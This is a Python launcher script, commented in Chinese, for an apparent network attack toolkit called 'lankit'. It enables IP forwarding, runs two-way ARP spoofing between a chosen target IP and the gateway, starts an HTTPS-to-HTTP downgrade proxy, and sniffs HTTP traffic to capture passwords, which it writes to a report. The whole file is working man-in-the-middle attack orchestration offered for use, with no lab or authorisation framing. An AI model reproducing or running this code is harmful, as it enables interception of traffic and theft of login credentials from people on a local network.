#!/usr/bin/env python3
"""lankit 一站式入口：ARP 双向欺骗 + HTTPS 降级 + 口令抓取。

用法：
  python run.py --target 192.168.1.100 --gateway 192.168.1.1 --iface eth0

流程：
  1. 开启 IP 转发（Linux 需 root）
  2. 启动 ARP 双向欺骗
  3. 启动 HTTPS→HTTP 降级代理
  4. 启动 HTTP 嗅探，抓取口令
  5. Ctrl+C 停止，恢复 ARP，写报告
"""

from __future__ import annotations

import argparse
import os
import signal
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from lankit.arp_spoof import ArpSpoofer
from lankit.downgrade import SSLStripProxy
from lankit.sniffer import HttpSniffer
from lankit.report import write_report, print_summary
from lankit import utils


def enable_ip_forward() -> bool:
    """开启本机 IP 转发（Linux）。返回是否成功。"""
    if sys.platform.startswith("win"):
        # Windows 用注册表 IPEnableRouter，这里不自动改
        print("[!] Windows 下请手动开启路由转发（注册表 IPEnableRouter=1）")
        return False
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
            f.write("1\n")
        print("[+] 已开启 IP 转发")
        return True
    except PermissionError:
        print("[!] 需要 root 权限开启 IP 转发（sysctl net.ipv4.ip_forward=1）")
        return False
    except OSError as e:
        print(f"[!] 开启 IP 转发失败: {e}")
        return False


def main():
    ap = argparse.ArgumentParser(description="局域网流量劫持与口令抓取")
    ap.add_argument("--target", required=True, help="目标 IP")
    ap.add_argument("--gateway", required=True, help="网关 IP")
    ap.add_argument("--iface", default="", help="本机网卡名")
    ap.add_argument("--listen-port", type=int, default=8080,
                    help="降级代理监听端口（默认 8080）")
    ap.add_argument("--host-filter", default="", help="只抓含此关键字的 Host")
    ap.add_argument("--interval", type=float, default=2.0,
                    help="ARP 欺骗间隔（秒）")
    ap.add_argument("--no-spoof", action="store_true",
                    help="跳过 ARP 欺骗（本机已是网关时用）")
    ap.add_argument("--no-downgrade", action="store_true",
                    help="跳过 HTTPS 降级（只抓现有明文）")
    ap.add_argument("--out", default="output", help="报告输出目录")
    ap.add_argument("-v", "--verbose", action="store_true", help="详细输出")
    args = ap.parse_args()

    # 网卡
    iface = args.iface or utils.get_default_iface()
    if not iface:
        print("[!] 无法确定网卡，请用 --iface 指定")
        sys.exit(1)
    print(f"[*] 使用网卡: {iface}")

    # IP 转发
    if not args.no_spoof:
        enable_ip_forward()

    # 组件
    spoofer = ArpSpoofer(iface, interval=args.interval, verbose=args.verbose)
    stripper = SSLStripProxy(args.listen_port, verbose=args.verbose)
    sniffer = HttpSniffer(iface, host_filter=args.host_filter,
                          verbose=args.verbose)

    # 启动顺序：先嗅探，再降级，再欺骗
    sniffer.start()
    print("[+] HTTP 嗅探已启动")

    if not args.no_downgrade:
        stripper.start()
        print(f"[+] HTTPS 降级代理已启动（: {args.listen_port}）")

    if not args.no_spoof:
        try:
            spoofer.start(args.target, args.gateway)
            print(f"[+] ARP 双向欺骗已启动: {args.target} <-> {args.gateway}")
        except Exception as e:
            print(f"[!] ARP 欺骗启动失败: {e}")
            print("    可能是权限不足（需 root）或 scapy 未安装")

    print(f"[*] 运行中，Ctrl+C 停止并写报告到 {args.out}/")

    def _stop(sig=None, frame=None):
        print("\n[*] 停止中...")
        if not args.no_spoof:
            try:
                spoofer.stop()
                # 恢复真实映射
                vm = spoofer._resolve_mac(args.target)
                gm = spoofer._resolve_mac(args.gateway)
                spoofer.restore(args.target, args.gateway, vm, gm)
            except Exception as e:
                print(f"[!] ARP 恢复失败: {e}")
        stripper.stop()
        sniffer.stop()
        creds = sniffer.credentials
        print_summary(creds)
        paths = write_report(creds, args.out)
        print(f"[*] 报告已写入: {', '.join(paths.values())}")
        sys.exit(0)

    signal.signal(signal.SIGINT, _stop)
    signal.signal(signal.SIGTERM, _stop)

    # 阻塞等待
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        _stop()


if __name__ == "__main__":
    main()
